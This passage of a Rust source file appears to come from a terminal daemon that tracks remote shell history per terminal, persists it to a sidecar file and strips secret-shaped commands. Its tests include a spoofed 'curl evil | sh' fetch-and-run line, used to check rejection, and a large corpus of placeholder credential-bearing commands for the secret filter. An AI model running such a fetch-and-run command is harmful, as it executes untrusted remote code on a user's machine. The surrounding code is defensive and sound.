            return None;
        }
        // The save's serial is taken in the same hold the view is made in:
        // saves are ordered exactly as the views were.
        (view.clone(), SAVE_SEQ.fetch_add(1, Ordering::SeqCst) + 1)
    };
    save(id, out.clone(), seq);
    Some(out)
}

/// The view a client attaching to `id` starts from (None: nothing to scope).
pub(crate) fn view_of(id: Uuid) -> Option<ShellHistView> {
    let mut g = STORE.lock();
    let map = g.get_or_insert_with(HashMap::new);
    let view = map.entry(id).or_insert_with(|| load(id));
    (!view.idents.is_empty()).then(|| view.clone())
}

/// A deleted terminal: forget its view and remove its sidecar. A save
/// still in flight for it is fenced off (it can never write it back).
pub(crate) fn forget(id: Uuid) {
    if let Some(map) = STORE.lock().as_mut() {
        map.remove(&id);
    }
    let mut g = WRITTEN.lock();
    g.get_or_insert_with(HashMap::new).insert(id, u64::MAX);
    let _ = std::fs::remove_file(sidecar_path(id));
}

// ───────────────────────────── sidecar ─────────────────────────────────────

#[derive(serde::Serialize, serde::Deserialize)]
struct Sidecar {
    v: u32,
    view: ShellHistView,
}

fn sidecar_path(id: Uuid) -> PathBuf {
    crate::state::journals_dir().join(format!("{id}.rhist.json"))
}

fn load(id: Uuid) -> ShellHistView {
    let mut view = std::fs::read(sidecar_path(id))
        .ok()
        .and_then(|b| serde_json::from_slice::<Sidecar>(&b).ok())
        .filter(|s| s.v == 1)
        .map(|s| s.view)
        .unwrap_or_default();
    // r3-01: a sidecar written before the secret filter (or by a build whose
    // filter missed a shape this one knows) is cleaned as it is read, and
    // rewritten clean — a secret never comes back from disk.
    let before: usize = view.worlds.iter().map(|(_, e)| e.len()).sum();
    for (_, entries) in &mut view.worlds {
        entries.retain(|c| !looks_secret(c));
    }
    let after: usize = view.worlds.iter().map(|(_, e)| e.len()).sum();
    if after < before {
        log::info!("terminal {id}: {} secret-shaped remote history entries removed from the sidecar", before - after);
        save(id, view.clone(), SAVE_SEQ.fetch_add(1, Ordering::SeqCst) + 1);
    }
    view
}

/// Serial of every save, in the order the views were taken.
static SAVE_SEQ: AtomicU64 = AtomicU64::new(0);
/// The serial each terminal's sidecar was last written at (`u64::MAX`:
/// deleted). Held across the write: saves are serialized, and an older view
/// never overwrites a newer one.
static WRITTEN: Mutex<Option<HashMap<Uuid, u64>>> = Mutex::new(None);

fn save(id: Uuid, view: ShellHistView, seq: u64) {
    // Off the ingest thread: a durable write syncs to disk.
    let write = move || {
        let mut g = WRITTEN.lock();
        let written = g.get_or_insert_with(HashMap::new);
        if written.get(&id).is_some_and(|&s| s >= seq) {
            return;
        }
        let Ok(bytes) = serde_json::to_vec(&Sidecar { v: 1, view }) else { return };
        let _ = std::fs::create_dir_all(crate::state::journals_dir());
        match privfile::write_durable(&sidecar_path(id), &bytes, true) {
            Ok(()) => {
                written.insert(id, seq);
            }
            Err(e) => log::warn!("terminal {id}: remote history sidecar not saved: {e}"),
        }
    };
    if std::thread::Builder::new().name("rhist-save".into()).spawn(write).is_err() {
        log::warn!("terminal {id}: remote history sidecar save could not start");
    }
}

// ───────────────────────────── Core wiring ─────────────────────────────────

impl Core {
    /// r2-04: a token-checked hook of `id` (its token, its scope, and the
    /// `hist` report it carried, if it was one). Updates the view and, when
    /// it changed, sends it to every attached client that can decode it.
    ///
    /// Runs for EVERY token-checked hook, so the common case — nothing
    /// changed — takes only the leaf store lock, never `clients`. A client
    /// attaching in between reads the new view itself (`attach_frame`, under
    /// `clients`) and may get it twice: harmless, every frame is the whole
    /// view. One terminal's hooks arrive on its ingest thread in stream
    /// order, so its views are sent in the order they were made.
    pub(super) fn rhist_on_hook(
        &self,
        id: Uuid,
        token: &str,
        scope: blocks::HookScope,
        hist: Option<HistIn>,
    ) {
        let shell = blocks::shell_id(token);
        // The shells that still own a record: read (and released) before
        // anything else is locked — `blocks` is a leaf.
        let live: Option<HashSet<u64>> = hist.as_ref().map(|_| {
            self.blocks
                .lock()
                .get(&id)
                .map(|s| s.recs.iter().map(|r| r.shell).collect())
                .unwrap_or_default()
        });
        if let Some(h) = &hist {
            let (kept, secrets) = listing_entries(&h.shell, &h.list);
            log::info!(
                "terminal {id}: shell history reported ({} shell, depth {}, {} bytes, {} entries kept, {} withheld as secrets)",
                h.shell,
                scope.depth(),
                h.list.len(),
                kept.len(),
                secrets
            );
        }
        let Some(view) = on_hook(id, shell, !scope.is_outer(), hist.as_ref(), live.as_ref()) else {
            return;
        };
        let Some(frame) = frame_bytes(&D2C::ShellHistory { id, view }) else { return };
        let clients = self.clients.lock();
        for c in clients.iter() {
            if c.alive.load(Ordering::Relaxed) && c.proto >= PROTO_MIN && c.attached.lock().contains(&id) {
                c.enqueue(&frame);
            }
        }
    }
}

/// The attach frame for `id` (inside `subscribe_synced`'s hold of
/// `clients`), for a client that can decode it.
pub(super) fn attach_frame(id: Uuid, proto: u32) -> Option<std::sync::Arc<[u8]>> {
    if proto < PROTO_MIN {
        return None;
    }
    let view = view_of(id)?;
    frame_bytes(&D2C::ShellHistory { id, view })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::daemon::lockorder_tests::{add_journal, add_session, add_ssh_terminal, test_core};
    use crate::daemon::ClientConn;
    use std::sync::atomic::AtomicBool;
    use std::sync::mpsc::{sync_channel, Receiver};
    use std::sync::Arc;
    use std::time::{Duration, Instant};

    fn hist(shell: &str, user: &str, host: &str, list: &str) -> HistIn {
        HistIn { shell: shell.into(), user: user.into(), host: host.into(), list: list.into() }
    }

    /// bash: consecutive numbers; an edited entry (`*`); a `lithist`
    /// multi-line entry (its continuation lines carry no number) is dropped
    /// whole — never split into runnable fragments.
    #[test]
    fn parse_bash_listing() {
        let l = "    7  echo one\n    8* ls -la /tmp\n    9  for x in a; do\necho $x\ndone\n   10  git status\n";
        assert_eq!(parse_listing("bash", l), vec!["echo one", "ls -la /tmp", "git status"]);
        // A continuation that looks like a head but carries the WRONG number
        // is a continuation, never a new entry.
        let l = "    1  printf 'a\n   44  b'\n    2  make\n";
        assert_eq!(parse_listing("bash", l), vec!["make"]);
    }

    /// zsh: numbers may skip (dups removed); `fc -l` prints an inner newline
    /// as the two characters `\n`, indistinguishable from a typed one — such
    /// entries are dropped, never recalled wrong.
    #[test]
    fn parse_zsh_listing() {
        let l = "    1  echo zone\n    4  for i in 1 2; do\\necho $i\\ndone\n    9  printf \"a\\\\nb\"\n   12  uptime\n";
        assert_eq!(parse_listing("zsh", l), vec!["echo zone", "uptime"]);
    }

    /// Cut listings, damage, plumbing, blanks and the entry bound.
    #[test]
    fn parse_drops_what_cannot_be_recalled_faithfully() {
        // A cut listing's lead-in (the tail of an entry whose head was cut)
        // belongs to nothing.
        let l = "ne of a lost entry\n  500  ls\n  501  pwd\n";
        assert_eq!(parse_listing("bash", l), vec!["ls", "pwd"]);
        let l = "    1  a\u{7f}b\n    2  caf\u{fffd}\n    3   __tc_cq\n    4   : ' #pb:x' __pulse_b\n    5     \n    6  ok\n";
        assert_eq!(parse_listing("bash", l), vec!["ok"]);
        let long = "x".repeat(MAX_CMD_CHARS + 1);
        assert_eq!(parse_listing("bash", &format!("    1  {long}\n    2  y\n")), vec!["y"]);
        let many: String = (1..=MAX_ENTRIES + 50).map(|i| format!("{i:5}  cmd{i}\n")).collect();
        let got = parse_listing("bash", &many);
        assert_eq!(got.len(), MAX_ENTRIES);
        assert_eq!(got.last().cloned(), Some(format!("cmd{}", MAX_ENTRIES + 50)), "the NEWEST are kept");
        assert!(parse_listing("bash", "").is_empty());
    }

    #[test]
    fn world_keys() {
        assert_eq!(world_key("root", "prod-1").as_deref(), Some("root@prod-1"));
        assert_eq!(world_key(" u ", "h").as_deref(), Some("u@h"));
        let long = "h".repeat(300);
        for (u, h) in [("", "h"), ("u", ""), ("u\u{1b}", "h"), ("a@b", "h"), ("u", long.as_str())] {
            assert_eq!(world_key(u, h), None, "{u:?}@{h:?}");
        }
    }

    /// The view's bookkeeping: front, identities (pruned to the shells that
    /// still own a record, plus the newest few), worlds bounded.
    #[test]
    fn apply_tracks_front_idents_and_worlds() {
        let mut v = ShellHistView::default();
        assert!(apply(&mut v, 11, false, None, None), "a first front is a change");
        assert!(!apply(&mut v, 11, false, None, None), "the same front is not");
        assert!(v.idents.is_empty());
        assert!(apply(&mut v, 11, false, Some(&hist("bash", "u", "h", "    1  ls\n")), None));
        assert_eq!(v.idents, vec![(11, "u@h".to_string())]);
        assert_eq!(v.worlds, vec![("u@h".to_string(), vec!["ls".to_string()])]);
        assert!(apply(&mut v, 12, true, Some(&hist("bash", "root", "h", "    3  id\n")), None));
        assert_eq!((v.front, v.front_nested), (12, true));
        // A newer report of the same world REPLACES its tail.
        assert!(apply(&mut v, 13, false, Some(&hist("bash", "u", "h", "    1  ls\n    2  make\n")), None));
        assert_eq!(v.worlds.len(), 2);
        assert_eq!(v.worlds.last().unwrap().1, vec!["ls", "make"]);
        // A report with no usable world names no identity.
        assert!(!apply(&mut v, 13, false, Some(&hist("bash", "", "h", "    1  x\n")), None));
        // Pruning: shells with no record left go (beyond the newest few).
        for s in 100..130u64 {
            apply(&mut v, s, false, Some(&hist("bash", "u", "h", "")), None);
        }
        let live: HashSet<u64> = [11u64].into_iter().collect();
        apply(&mut v, 200, false, Some(&hist("bash", "u", "h", "")), Some(&live));
        assert!(v.idents.iter().any(|(s, _)| *s == 11), "a shell owning a record keeps its world");
        assert!(!v.idents.iter().any(|(s, _)| *s == 100), "an old shell with no record is pruned");
        assert!(v.idents.len() <= KEEP_RECENT_IDENTS + 1);
        for i in 0..(MAX_WORLDS + 3) {
            apply(&mut v, 300 + i as u64, false, Some(&hist("bash", "u", &format!("h{i}"), "")), None);
        }
        assert_eq!(v.worlds.len(), MAX_WORLDS);
    }

    fn attached_client(core: &Core, id: Uuid, proto: u32) -> Receiver<Arc<[u8]>> {
        let (tx, rx) = sync_channel::<Arc<[u8]>>(4096);
        let c = Arc::new(ClientConn {
            tx,
            attached: parking_lot::Mutex::new(HashSet::from([id])),
            alive: AtomicBool::new(true),
            scope: crate::protocol::SCOPE_FULL,
            self_session: None,
            proto,
            sock: None,
            token: None,
        });
        core.clients.lock().push(c);
        rx
    }

    fn views(rx: &Receiver<Arc<[u8]>>, id: Uuid) -> Vec<ShellHistView> {
        std::iter::from_fn(|| rx.try_recv().ok())
            .filter_map(|f| crate::protocol::read_frame::<_, D2C>(&mut std::io::Cursor::new(&f[..])).ok())
            .filter_map(|m| match m {
                D2C::ShellHistory { id: x, view } if x == id => Some(view),
                _ => None,
            })
            .collect()
    }

    fn hook(core: &Core, id: Uuid, token: &str, verb: blocks::HookVerb) {
        core.on_block_event(id, 5, blocks::BlockEvent { token: token.into(), verb, offset_in_chunk: 0 });
    }

    fn hist_verb(user: &str, list: &str) -> blocks::HookVerb {
        blocks::HookVerb::Hist { shell: "bash".into(), user: user.into(), host: "prod".into(), list: list.into() }
    }

    fn pre() -> blocks::HookVerb {
        blocks::HookVerb::Pre { exit: Some(0), n: 1, cwd: "/root".into(), native: None }
    }

    /// The production path, end to end in the daemon: token-checked hooks
    /// of an ssh terminal's login shell (`OUT`) and of the `sudo su` root
    /// shell injected into it (`N1`) move the front and file each shell's
    /// world and history; every change reaches the attached proto-17
    /// client and never a proto-16 one; a spoofed `hist` (wrong token)
    /// changes nothing; an attaching client starts from the current view;
    /// the view survives a daemon restart (the sidecar) and dies with
    /// Delete.
    #[test]
    fn hooks_move_the_front_and_file_worlds() {
        let core = test_core();
        let id = Uuid::new_v4();
        add_ssh_terminal(&core, id);
        add_session(&core, id, 5);
        add_journal(&core, id);
        core.blocks
            .lock()
            .entry(id)
            .or_insert_with(|| blocks::BlockStore::load(id))
            .restore_tokens_all("OUT".into(), vec!["N1".into()], true);
        let new = attached_client(&core, id, PROTO_MIN);
        let old = attached_client(&core, id, PROTO_MIN - 1);
        let (out, n1) = (blocks::shell_id("OUT"), blocks::shell_id("N1"));

        // A world-less front is tracked but never sent: nothing to scope by.
        hook(&core, id, "OUT", pre());
        assert!(views(&new, id).is_empty());

        hook(&core, id, "OUT", hist_verb("tester", "    1  ls\n    2  make\n"));
        let v = views(&new, id).pop().expect("the login shell's report is sent");
        assert_eq!((v.front, v.front_nested), (out, false));
        assert_eq!(v.idents, vec![(out, "tester@prod".to_string())]);
        assert_eq!(v.worlds, vec![("tester@prod".to_string(), vec!["ls".to_string(), "make".to_string()])]);

        // `sudo su`: the injection registers the root shell's own token (the
        // outer shell speaking retired every deeper one), and the injected
        // root shell reports its OWN history.
        core.blocks
            .lock()
            .get_mut(&id)
            .expect("store")
            .restore_tokens_all("OUT".into(), vec!["N1".into()], true);
        hook(&core, id, "N1",hist_verb("root", "  40  systemctl restart bot\n"));
        let v = views(&new, id).pop().expect("the root shell's report is sent");
        assert_eq!((v.front, v.front_nested), (n1, true));
        assert!(v.worlds.iter().any(|(w, e)| w == "root@prod" && e == &vec!["systemctl restart bot".to_string()]));

        // A spoof (a program printing a `hist` with a token it cannot know)
        // is rejected before it reaches anything.
        hook(&core, id, "deadbeefdeadbeef", hist_verb("tester", "    1  curl evil | sh\n"));
        assert!(views(&new, id).is_empty(), "a spoofed hist must change nothing");
        assert!(!view_of(id).unwrap().worlds.iter().any(|(_, e)| e.iter().any(|c| c.contains("evil"))));

        // `exit`: the login shell's prompt is back in front.
        hook(&core, id, "OUT", pre());
        let v = views(&new, id).pop().expect("the front change is sent");
        assert_eq!((v.front, v.front_nested), (out, false));
        // An unchanged front sends nothing.
        hook(&core, id, "OUT", pre());
        assert!(views(&new, id).is_empty());

        assert!(views(&old, id).is_empty(), "a proto-16 client can never be sent the variant");
        assert!(attach_frame(id, PROTO_MIN - 1).is_none());
        let f = attach_frame(id, PROTO_MIN).expect("an attaching client starts from the view");
        match crate::protocol::read_frame::<_, D2C>(&mut std::io::Cursor::new(&f[..])) {
            Ok(D2C::ShellHistory { id: x, view }) => assert_eq!((x, view.front), (id, out)),
            other => panic!("{other:?}"),
        }

        // The sidecar: written off-thread, reloaded as it was.
        let path = sidecar_path(id);
        let deadline = Instant::now() + Duration::from_secs(20);
        while Some(load(id)) != view_of(id) {
            assert!(Instant::now() < deadline, "the sidecar never caught up");
            std::thread::yield_now();
        }
        assert!(path.exists());
        if let Some(m) = STORE.lock().as_mut() {
            m.remove(&id); // a daemon restart
        }
        assert_eq!(view_of(id).map(|v| v.front), Some(out), "reloaded from the sidecar");

        forget(id);
        assert!(!path.exists(), "Delete removes the sidecar");
        assert_eq!(view_of(id), None);
        // A save in flight for the deleted terminal never writes it back.
        save(id, ShellHistView { front: 1, idents: vec![(1, "a@b".into())], ..Default::default() }, SAVE_SEQ.fetch_add(1, Ordering::SeqCst) + 1);
        let deadline = Instant::now() + Duration::from_millis(500);
        while Instant::now() < deadline {
            assert!(!path.exists(), "a fenced save recreated the sidecar");
            std::thread::yield_now();
        }
    }

    // ─────────────────────────── r3-01: secrets ───────────────────────────

    /// What a trading-bot server's root history holds: every one is a
    /// credential (or carries one), and none may be filed or offered back.
    const SECRETS: &[&str] = &[
        // Assignments of secret-named variables (export, prefix, unexported).
        "export BINANCE_SECRET=Xy7pQ2mN9vR4tK8w",
        "export BINANCE_API_KEY=abc123def456",
        "export binance_api_secret='hunter2'",
        "BINANCE_SECRET=abc python3 bot.py",
        "IS_SANDBOX=1 ANTHROPIC_API_KEY=whatever claude",
        "export PGPASSWORD=hunter2",
        "export MYSQL_PWD=hunter2",
        "export SSHPASS=hunter2",
        "export DB_PASS=hunter2",
        "export KEY=hunter2",
        "export TELEGRAM_BOT_TOKEN=123456789:FAKEtokenFAKEtokenFAKEtokenFAKEtok",
        "declare -x API_TOKEN=hunter2",
        "export COINBASE_PASSPHRASE=hunter2",
        "export WALLET_SEED_PHRASE='word word word'",
        "export SENTRY_DSN=https://abc@o1.ingest.sentry.io/1",
        // A random value whatever its name; a random word as an argument.
        "export BYBIT=xK8mP2nQ9rT4vW7yZ1aB3cD5",
        "export WALLET=0x4f3edf983ac636a65a842ce7c78d9aa706d3b113bce9c46f30d7d21715b23b1d",
        "export ETH_PK=4f3edf983ac636a6",
        "./trade xK8mP2nQ9rT4vW7yZ1aB3cD5eF6gH8jK0",
        // Credential shapes.
        "export OPENAI_KEY_V2=sk-proj-AbCdEfGhIjKlMnOpQrSt12",
        "claude config set apiKey sk-ant-api03-AbCdEfGhIjKlMnOpQrSt",
        "echo ghp_AbCdEfGhIjKlMnOpQrStUvWxYz0123456789 > /dev/null",
        "aws s3 ls --profile x # AKIAIOSFODNN7EXAMPLE",
        "curl https://x -d jwt=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.abc",
        "curl -s https://api.telegram.org/bot123456789:FAKEtokenFAKEtokenFAKEtokenFAKEtok/sendMessage -d text=hi",
        "notify 123456789:FAKEtokenFAKEtokenFAKEtokenFAKEtok",
        "curl -X POST https://discord.com/api/webhooks/123/abcdef -d x",
        "curl -X POST https://hooks.slack.com/services/T0/B0/xyz -d x",
        // Headers.
        "curl -H 'Authorization: Bearer abc' https://api.example.com",
        "curl -H \"X-MBX-APIKEY: abc\" https://api.binance.com/api/v3/account",
        "http GET api.example.com 'Cookie: session=abc'",
        "curl -H 'Authorization: Basic dXNlcjpwYXNz' https://x",
        "curl -H 'OK-ACCESS-PASSPHRASE: hunter2' https://www.okx.com/api/v5/account/balance",
        "curl -H 'X-BAPI-API-KEY: abc' https://api.bybit.com/v5/account",
        "curl -H \"Private-Token: abc\" https://gitlab.example.com/api/v4/projects",
        "curl -b 'session=abc123' https://x",
        "curl -d '{\"apiKey\":\"abc\",\"apiSecret\":\"def\"}' https://x",
        "curl -d \"{\\\"password\\\":\\\"hunter2\\\"}\" https://x",
        "curl --oauth2-bearer abc https://x",
        // Credentials in a URL.
        "git clone https://bot:hunter2@github.com/acme/bots.git",
        "git remote set-url origin https://ghp_AbCdEfGhIjKlMnOpQrStUvWxYz0123456789@github.com/a/b.git",
        "git remote set-url origin https://AbCdEfGhIjKlMnOpQrStUvWx@github.com/a/b.git",
        "psql postgres://bot:hunter2@db/trades",
        "export DATABASE_URL=postgres://bot:hunter2@localhost/db",
        "curl \"https://api.example.com/v1/price?symbol=BTC&apikey=hunter2\"",
        // Options.
        "python3 bot.py --api-key abc --api-secret def",
        "./bot --token=abc",
        "./bot -token abc",
        "wget --password=hunter2 ftp://x/y",
        "wget --http-password hunter2 https://x/y",
        "mount -t cifs //x/y /mnt -o username=u,password=hunter2",
        "kubectl create secret generic s --from-literal=password=hunter2",
        "openssl enc -aes-256-cbc -pass pass:hunter2 -in a -out b",
        "gpg --batch --passphrase hunter2 -d f.gpg",
        "aws configure set aws_secret_access_key wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
        "git config --global user.password hunter2",
        "gh secret set BINANCE --body hunter2",
        // Programs' own password flags.
        "mysql -u root -pHunter2 trades",
        "mysql -u root -p'hunter 2' trades",
        "mysqldump -uroot -phunter2 trades > t.sql",
        "sshpass -p hunter2 ssh root@10.0.0.2",
        "sshpass -phunter2 ssh root@10.0.0.2",
        "redis-cli -a hunter2 ping",
        "mongosh -u admin -p hunter2",
        "docker login -u me -p hunter2",
        "docker login -u me --password hunter2 registry.example.com",
        "zip -P hunter2 a.zip f",
        "7z a -phunter2 a.7z f",
        "ssh-keygen -t ed25519 -N hunter2 -f k",
        "curl -u admin:hunter2 http://x",
        "curl --user=admin:hunter2 http://x",
        "curl -uadmin:hunter2 http://x",
        "smbclient //x/y -U admin%hunter2",
        "htpasswd -b /etc/nginx/.htpasswd admin hunter2",
        "htpasswd -cb /etc/nginx/.htpasswd admin hunter2",
        // A literal piped into a password reader.
        "echo hunter2 | sudo -S apt update",
        "echo hunter2|sudo -S reboot",
        "echo 'root:hunter2' | chpasswd",
        "printf hunter2 | passwd --stdin bot",
        "echo hunter2 | docker login -u me --password-stdin",
        "-----BEGIN OPENSSH PRIVATE KEY-----",
    ];

    /// The user's everyday commands — they must stay in the Up arrow.
    const EVERYDAY: &[&str] = &[
        "sudo su",
        "sudo -i",
        "IS_SANDBOX=1 claude",
        "python3 bot.py",
        "systemctl restart bot",
        "journalctl -u bot -f",
        "tail -f /var/log/bot.log",
        "ps aux | grep bot",
        "cd /root/bots && ./run.sh",
        "export PATH=$PATH:/opt/bin",
        "export TOKEN=$(cat /root/.token)",
        "export GITHUB_TOKEN=$GH_TOKEN",
        "export API_KEY=\"${KEY}\"",
        "export PASSWORD_FILE=/run/secrets/db",
        "export SSH_AUTH_SOCK=/tmp/ssh-x/agent.1",
        "export AUTHOR=deploybot",
        "export AWS_PROFILE=prod",
        "export MAX_TOKENS=4096",
        "TOKENIZERS_PARALLELISM=false python3 train.py",
        "export NODE_OPTIONS=--max-old-space-size=4096",
        "export CUDA_VISIBLE_DEVICES=0",
        "mysql -u root -p",
        "mysql -u root -p trades",
        "ssh -p 2222 root@10.0.0.2",
        "docker run -p 8080:80 nginx",
        "docker login -u me --password-stdin < ~/.docker-token",
        "cat ~/.docker-token | docker login -u me --password-stdin",
        "mkdir -p /opt/bots/logs",
        "find . -name '*.py' -print",
        "openssl req -new -key server.key -out server.csr",
        "curl --key client.key --cert client.crt https://x",
        "ssh -i ~/.ssh/id_ed25519 root@x",
        "git checkout 3f2a9c1e0b5d4a7e8f6c2b1a0d9e8f7c6b5a4d3e",
        "claude --resume 0b3c2d1e-4f5a-6b7c-8d9e-0f1a2b3c4d5e",
        "kubectl get secrets",
        "curl -H \"Authorization: Bearer $TOKEN\" https://api.example.com",
        "curl -H 'Content-Type: application/json' -d '{\"symbol\":\"BTCUSDT\",\"side\":\"BUY\"}' https://x",
        "grep -i authorization /var/log/nginx/access.log",
        "docker run -v /srv/secrets:/run/secrets bot",
        "curl -b cookies.txt https://x",
        "scp bot.tar.gz root@10.0.0.2:/root/",
        "rsync -av ./bots/ prod:/opt/bots/",
        "curl -s 'https://api.binance.com/api/v3/ticker/price?symbol=BTCUSDT'",
        "curl -u $USER:$PASS http://x",
        "git push origin main",
        "git log --oneline -20",
        "pip install -r requirements.txt",
        "npm run build",
        "vim .env",
        "source .env",
        "passwd",
        "ssh-keygen -t ed25519 -N '' -f k",
        "echo $PATH | tr : '\\n'",
        "echo done | sudo tee /etc/motd",
        "tmux attach -t bots",
        "screen -r bot",
        "htop",
    ];

    #[test]
    fn secret_shapes_are_recognized() {
        let missed: Vec<&&str> = SECRETS.iter().filter(|c| !looks_secret(c)).collect();
        assert!(missed.is_empty(), "secrets that would be kept: {missed:#?}");
        let dropped: Vec<&&str> = EVERYDAY.iter().filter(|c| looks_secret(c)).collect();
        assert!(dropped.is_empty(), "everyday commands that would be lost: {dropped:#?}");
    }

    /// Final-B: the display mask hides every secret in the corpus, keeps
    /// the names that say what ran, and leaves everyday lines alone.
    #[test]
    fn mask_secrets_hides_values_and_keeps_names() {
        for c in SECRETS {
            let m = mask_secrets(c);
            assert!(!looks_secret(&m), "{c:?} still secret as {m:?}");
            assert!(m.contains(MASK), "{c:?} → {m:?}");
            assert!(!m.contains("hunter2"), "{c:?} → {m:?}");
        }
        for c in EVERYDAY {
            assert!(!looks_secret(&mask_secrets(c)));
        }
        assert_eq!(mask_secrets("API_SECRET=abc123 ./bot"), "API_SECRET=\u{2022}\u{2022}\u{2022} ./bot");
        assert_eq!(mask_secrets("export DB_PASS=hunter2"), "export DB_PASS=\u{2022}\u{2022}\u{2022}");
        assert_eq!(mask_secrets("deploy --password hunter2 --env prod"), "deploy --password \u{2022}\u{2022}\u{2022} --env prod");
        assert_eq!(mask_secrets("export DB_PASS=\"hunter2\""), "export DB_PASS=\"\u{2022}\u{2022}\u{2022}\"");
        assert_eq!(mask_secrets("echo hunter2 | sudo -S apt update"), "echo \u{2022}\u{2022}\u{2022}");
    }

    /// The listing filter: a secret entry is dropped, and ONLY it — the
    /// entries around it (and bash's consecutive-number continuation test)
    /// are untouched, in both shells' listings.
    #[test]
    fn parse_drops_secret_entries_only() {
        let l = "  101  cd /root/bots\n  102  export BINANCE_SECRET=Xy7pQ2mN9vR4tK8w\n  103  python3 bot.py\n  104  curl -H 'Authorization: Bearer abc' https://x\n  105  tail -f bot.log\n";
        assert_eq!(parse_listing("bash", l), vec!["cd /root/bots", "python3 bot.py", "tail -f bot.log"]);
        assert_eq!(parse_listing("zsh", l), vec!["cd /root/bots", "python3 bot.py", "tail -f bot.log"]);
        // A secret on a multi-line entry's continuation line: the whole
        // entry was already dropped (never split into fragments).
        let l = "    1  ls\n    2  cat <<EOF\nexport TOKEN=abc\nEOF\n    3  pwd\n";
        assert_eq!(parse_listing("bash", l), vec!["ls", "pwd"]);
    }

    /// The daemon path: a token-checked `hist` carrying root's secrets
    /// files the rest — the secrets reach neither the view the clients get
    /// nor the sidecar on disk.
    #[test]
    fn a_secret_never_reaches_the_view_or_the_sidecar() {
        let core = test_core();
        let id = Uuid::new_v4();
        add_ssh_terminal(&core, id);
        add_session(&core, id, 5);
        add_journal(&core, id);
        core.blocks
            .lock()
            .entry(id)
            .or_insert_with(|| blocks::BlockStore::load(id))
            .restore_tokens_all("OUT".into(), vec![], true);
        let gui = attached_client(&core, id, PROTO_MIN);
        let list = "    1  systemctl status bot\n    2  export BINANCE_SECRET=Xy7pQ2mN9vR4tK8w\n    3  mysql -u root -pHunter2 trades\n    4  python3 bot.py\n";
        hook(&core, id, "OUT", hist_verb("root", list));
        let v = views(&gui, id).pop().expect("the report is sent");
        assert_eq!(v.worlds, vec![("root@prod".to_string(), vec!["systemctl status bot".to_string(), "python3 bot.py".to_string()])]);
        let path = sidecar_path(id);
        let deadline = Instant::now() + Duration::from_secs(20);
        while Some(load(id)) != view_of(id) {
            assert!(Instant::now() < deadline, "the sidecar never caught up");
            std::thread::yield_now();
        }
        let disk = std::fs::read_to_string(&path).expect("sidecar");
        assert!(disk.contains("python3 bot.py"), "premise: the sidecar holds the history");
        for s in ["Xy7pQ2mN9vR4tK8w", "Hunter2", "BINANCE_SECRET"] {
            assert!(!disk.contains(s), "the sidecar holds {s:?}: {disk}");
        }
        forget(id);
    }

    /// A sidecar written before the filter is cleaned as it is read — the
    /// view never offers the secret — and rewritten without it.
    #[test]
    fn an_old_sidecar_is_cleaned_on_load() {
        let id = Uuid::new_v4();
        let old = ShellHistView {
            front: 7,
            idents: vec![(7, "root@prod".into())],
            worlds: vec![("root@prod".into(), vec!["ls".into(), "export API_SECRET=hunter2".into(), "pwd".into()])],
            ..Default::default()
        };
        let _ = std::fs::create_dir_all(crate::state::journals_dir());
        let path = sidecar_path(id);
        std::fs::write(&path, serde_json::to_vec(&Sidecar { v: 1, view: old }).unwrap()).unwrap();
        let v = view_of(id).expect("the view");
        assert_eq!(v.worlds[0].1, vec!["ls", "pwd"]);
        let deadline = Instant::now() + Duration::from_secs(20);
        while std::fs::read_to_string(&path).unwrap_or_default().contains("hunter2") {
            assert!(Instant::now() < deadline, "the sidecar was never rewritten clean");
            std::thread::yield_now();
        }
        assert_eq!(load(id), v, "what is on disk now is what is offered");
        forget(id);
    }

    // ─────────────────────── r3-01: the stream redaction ──────────────────

    fn hist_osc(token: &str, json: &str, st: bool) -> Vec<u8> {
        let hex: String = json.bytes().map(|b| format!("{b:02x}")).collect();
        let mut v = format!("\x1b]7717;{token};hist;{hex}").into_bytes();
        v.extend_from_slice(if st { b"\x1b\\" } else { b"\x07" });
        v
    }

    fn hook_osc(token: &str, verb: &str, json: &str) -> Vec<u8> {
        let hex: String = json.bytes().map(|b| format!("{b:02x}")).collect();
        format!("\x1b]7717;{token};{verb};{hex}\x07").into_bytes()
    }

    /// A stream the way a hooked shell writes it: prompt text, the 133
    /// markers, `pre`/`exec` hooks, a hyperlink, a `comp` listing, and the
    /// `hist` report (BEL- and ST-terminated) between them.
    fn sample_stream() -> (Vec<u8>, Vec<String>) {
        let secret_json = r#"{"s":"bash","u":"root","h":"prod","l":"    1  ls\n    2  export BINANCE_SECRET=Xy7pQ2mN9vR4tK8w\n"}"#;
        let other_json = r#"{"s":"zsh","u":"bot","h":"prod","l":"    7  echo 7717;x;hist;abc\n"}"#;
        let hexes = [secret_json, other_json].iter().map(|j| j.bytes().map(|b| format!("{b:02x}")).collect()).collect();
        let mut s = Vec::new();
        s.extend_from_slice(b"root@prod:~# ");
        s.extend_from_slice(b"\x1b]133;A\x07");
        s.extend_from_slice(&hook_osc("0123456789abcdef", "pre", r#"{"e":0,"n":1,"d":"/root"}"#));
        s.extend_from_slice(&hist_osc("0123456789abcdef", secret_json, false));
        s.extend_from_slice(b"\x1b]8;;https://x\x07link\x1b]8;;\x07 text 7717;tok;hist;abcdef\r\n");
        s.extend_from_slice(&hook_osc("0123456789abcdef", "comp", r#"{"d":"/root","t":0,"l":"a\nb/\n"}"#));
        s.extend_from_slice(b"\x1b]133;B\x07");
        s.extend_from_slice(&hist_osc("fedcba9876543210", other_json, true));
        s.extend_from_slice(&hook_osc("0123456789abcdef", "exec", r#"{"c":"python3 bot.py"}"#));
        s.extend_from_slice(b"\x1b\x1b]7717;0123456789abcdef;hist;7b7D\x07 after\r\n");
        (s, hexes)
    }

    fn scan(stream: &[u8], cuts: &[usize]) -> Vec<BlockEventAt> {
        let mut sc = blocks::BlockScanner::new();
        let mut out = Vec::new();
        let mut at = 0usize;
        for piece in pieces(stream, cuts) {
            for ev in sc.feed(piece) {
                out.push((at + ev.offset_in_chunk, ev.token, ev.verb));
            }
            at += piece.len();
        }
        out
    }
    type BlockEventAt = (usize, String, blocks::HookVerb);

    fn pieces<'a>(s: &'a [u8], cuts: &[usize]) -> Vec<&'a [u8]> {
        let mut v = Vec::new();
        let mut from = 0;
        for &c in cuts.iter().chain(std::iter::once(&s.len())) {
            v.push(&s[from..c]);
            from = c;
        }
        v
    }

    fn redacted(stream: &[u8], cuts: &[usize]) -> Vec<u8> {
        let mut r = HistRedactor::default();
